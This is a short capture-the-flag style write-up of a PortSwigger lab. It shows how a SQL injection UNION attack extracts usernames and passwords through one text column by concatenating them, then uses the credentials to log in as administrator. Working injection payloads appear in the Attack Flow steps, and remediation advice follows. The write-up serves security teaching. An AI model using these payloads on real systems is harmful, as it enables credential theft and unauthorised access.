# Lab: SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection UNION attack, retrieving multiple values in a single column](https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column)

## Overview

The query returns 2 columns but only 1 accepts string data. To retrieve both username and password, they must be concatenated into a single string using the database's string concatenation operator.

## Key Concepts

- **String concatenation in SQL:** Oracle/PostgreSQL use `||`, MySQL uses `CONCAT()` or space, MSSQL uses `+`. Concatenating with a separator (e.g. `~`) makes parsing the result straightforward.
- **Single text column constraint:** When only one column accepts strings, multiple values must be combined before injection.

## Attack Flow

### Step 1 — Determine columns and types

```
' UNION SELECT NULL,NULL--      ← 2 columns
' UNION SELECT NULL,'a'--       ← column 2 accepts text; column 1 does not
```

### Step 2 — Concatenate username and password

Using `||` (PostgreSQL/Oracle):
```
' UNION SELECT NULL,username||'~'||password FROM users--
```

The response contains entries like `administrator~s3cr3tp4ss`.

### Step 3 — Log in as administrator

Split the result on `~`, use the password at `/login` — lab solved.

## Remediation

- Use parameterised queries.
- Apply least privilege to the database user.
